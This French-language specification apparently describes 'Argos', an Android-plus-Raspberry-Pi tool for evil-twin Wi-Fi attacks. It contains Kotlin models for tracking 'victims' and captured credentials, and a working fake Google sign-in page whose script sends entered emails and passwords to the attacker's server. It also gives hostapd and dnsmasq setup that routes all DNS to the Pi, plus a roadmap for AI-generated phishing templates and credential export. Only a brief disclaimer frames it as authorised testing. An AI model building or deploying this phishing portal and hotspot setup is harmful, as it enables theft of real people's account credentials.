# Spécification Evil Twin - Argos

:::danger
**AVERTISSEMENT** : Cette fonctionnalité est strictement réservée aux tests autorisés. L'utilisation malveillante est illégale.
:::

[TOC]

---

## 🎯 Vue d'ensemble

### Workflow complet

```mermaid
graph TB
    Lab[Écran Lab] --> Script[Script: Émuler réseau]
    Script --> Modal[Modal configuration]
    Modal --> Launch[Lancement Evil Twin]
    Launch --> Monitor[Écran surveillance]
    
    Monitor --> Tab1[Onglet Victimes]
    Monitor --> Tab2[Onglet Détails]
    
    Tab1 --> Swipe[Swipe victime]
    Swipe --> Tab2
    
    Tab2 --> Creds[Credentials capturés]
    Tab2 --> Traffic[Trafic temps réel]
    
    Monitor --> Stop[Arrêter Evil Twin]
    Stop --> Save[Sauvegarde en BDD]
    Save --> History[Historique]
    
    style Lab fill:#e3f2fd
    style Monitor fill:#fff3e0
    style Creds fill:#ffebee
    style History fill:#e8f5e9
```

---

## 🔧 Architecture technique

### Communication App ↔ Raspberry Pi

```mermaid
sequenceDiagram
    participant App as App Android
    participant API as API REST (Pi)
    participant Hostapd as Hostapd
    participant Portal as Captive Portal
    participant Victim as Victime
    
    App->>API: POST /evil-twin/start
    API->>Hostapd: Démarre hotspot
    API->>Portal: Démarre serveur web
    API-->>App: WebSocket connected
    
    Victim->>Hostapd: Connexion WiFi
    Hostapd-->>API: Nouvelle victime
    API-->>App: WS: new_victim
    
    Victim->>Portal: GET /
    Portal-->>Victim: Page captive
    Victim->>Portal: POST /login (credentials)
    Portal-->>API: Credentials capturés
    API-->>App: WS: credentials_captured
    
    App->>API: POST /evil-twin/stop
    API->>Hostapd: Arrête hotspot
    API-->>App: Données sauvegardées
```

---

## 📊 Modèles de données

### Evil Twin Session

```kotlin
data class EvilTwinSession(
    val id: String,
    val networkSsid: String,
    val securityType: SecurityType,
    val channel: Int,
    val captivePortalTemplate: String,
    val startedAt: Long,
    val stoppedAt: Long? = null,
    val status: EvilTwinStatus,
    val victimsCount: Int = 0,
    val credentialsCount: Int = 0
)

enum class EvilTwinStatus {
    CONFIGURING,
    STARTING,
    ACTIVE,
    STOPPING,
    STOPPED,
    ERROR
}
```

### Victim

```kotlin
data class Victim(
    val id: String,
    val sessionId: String,
    val macAddress: String,
    val ipAddress: String,
    val hostname: String,
    val deviceType: DeviceType,
    val connectedAt: Long,
    val disconnectedAt: Long? = null,
    val credentialsCaptured: Boolean = false
)

enum class DeviceType {
    ANDROID, IOS, WINDOWS, MAC, LINUX, OTHER
}
```

### Credentials

```kotlin
data class CapturedCredentials(
    val id: String,
    val victimId: String,
    val email: String,      // Chiffré
    val password: String,   // Chiffré
    val capturedAt: Long,
    val portalType: String  // "google", "facebook", etc.
)
```

---

## 🌐 Templates de portail captif

### Structure d'un template

```html
<!DOCTYPE html>
<html>
<head>
    <title>Sign in - Google Accounts</title>
    <style>
        /* Styles Google-like */
        body { font-family: 'Roboto', sans-serif; }
        .logo { /* Logo récupéré */ }
        .btn-primary { background: #1a73e8; }
    </style>
</head>
<body>
    <div class="container">
        <img src="logo.png" class="logo">
        <h1>Sign in</h1>
        <form id="loginForm" action="/submit" method="POST">
            <input type="email" name="email" placeholder="Email">
            <input type="password" name="password" placeholder="Password">
            <button type="submit">Next</button>
        </form>
    </div>
    <script>
        // Capture et envoi des credentials
        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const data = {
                email: this.email.value,
                password: this.password.value
            };
            
            fetch('/capture', {
                method: 'POST',
                body: JSON.stringify(data)
            }).then(() => {
                // Redirection vers vrai site
                window.location.href = 'https://www.google.com';
            });
        });
    </script>
</body>
</html>
```

---

## 🚀 Roadmap d'implémentation

### Phase 1 : MVP (Minimum Viable Product)
- [ ] Modal de configuration Evil Twin
- [ ] Script "Émuler réseau" dans le Lab
- [ ] Badge Raspberry Pi sur scripts
- [ ] Lancement basique (1 template fixe)
- [ ] Écran surveillance simple (liste victimes)
- [ ] Bouton arrêter

### Phase 2 : Surveillance avancée
- [ ] Onglets Victimes/Détails
- [ ] Swipe pour voir détails
- [ ] Affichage credentials
- [ ] Trafic temps réel
- [ ] Notifications push

### Phase 3 : Templates et IA
- [ ] Liste templates SSO
- [ ] Preview des templates
- [ ] Génération IA (scraping)
- [ ] Sauvegarde templates personnalisés

### Phase 4 : Historique et export
- [ ] Sauvegarde sessions en BDD
- [ ] Historique consultable
- [ ] Export CSV/JSON/PDF
- [ ] Logs d'audit

---

## 📝 Notes d'implémentation

### Prérequis Raspberry Pi

**Logiciels à installer :**
```bash
# Hotspot WiFi
sudo apt install hostapd dnsmasq

# Serveur web
sudo apt install nginx

# Capture réseau
sudo apt install tcpdump tshark

# API Python
pip3 install flask flask-socketio
```

### Commandes clés

**Démarrer hotspot :**
```bash
sudo hostapd /etc/hostapd/hostapd.conf
```

**Configuration dnsmasq :**
```
# Toutes requêtes DNS → IP du Pi
address=/#/192.168.50.1
```

---

*Spécification Evil Twin - Argos v1.0*

